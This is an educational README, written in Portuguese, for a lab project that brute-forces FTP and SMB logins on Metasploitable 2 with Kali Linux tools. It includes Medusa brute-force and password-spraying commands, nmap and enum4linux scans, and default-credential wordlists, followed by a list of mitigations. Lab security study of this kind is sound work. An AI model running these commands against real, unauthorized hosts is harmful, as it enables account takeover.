# medusa-kali-bruteforce-lab
Este projeto demonstra ataques simulados de força bruta utilizando Kali Linux, Medusa e Metasploitable 2 em um ambiente controlado de laboratório.


# Projeto: Ataques de Força Bruta com Medusa

## Descrição

Este projeto apresenta estudos sobre ataques de força bruta utilizando Kali Linux e a ferramenta Medusa em ambientes vulneráveis.

O objetivo foi compreender técnicas de brute force, enumeração de serviços e medidas de mitigação em ambientes controlados.

⚠️ Projeto educacional.

---

# Ferramentas Estudadas

- Kali Linux
- Medusa
- Nmap
- DVWA
- Metasploitable 2
- Enum4linux

---

# Exemplos de Comandos

## Scan de rede com Nmap

```bash
nmap -sV 192.168.56.20
```

## Ataque FTP com Medusa

```bash
medusa -h 192.168.56.20 -U users.txt -P passwords.txt -M ftp
```

## Enumeração SMB

```bash
enum4linux 192.168.56.20
```

## Password Spraying SMB

```bash
medusa -h 192.168.56.20 -u msfadmin -P passwords.txt -M smbnt
```

---

# Wordlists de Exemplo

## users.txt

```txt
admin
user
msfadmin
root
```

## passwords.txt

```txt
123456
password
admin
msfadmin
root
```

---

# Vulnerabilidades Observadas

- Senhas fracas
- Serviços expostos
- Falta de limitação de tentativas
- Configurações inseguras

---

# Medidas de Mitigação

- MFA
- Senhas fortes
- Rate limiting
- Firewall
- IDS/IPS
- Hardening
- Monitoramento de logs

---

# Aprendizados

Durante o estudo foi possível compreender:

- Funcionamento de ataques brute force
- Enumeração de serviços
- Importância da segurança de senhas
- Boas práticas defensivas
- Conceitos de auditoria de segurança

---

# Aviso Legal

Projeto desenvolvido exclusivamente para fins acadêmicos e educacionais.
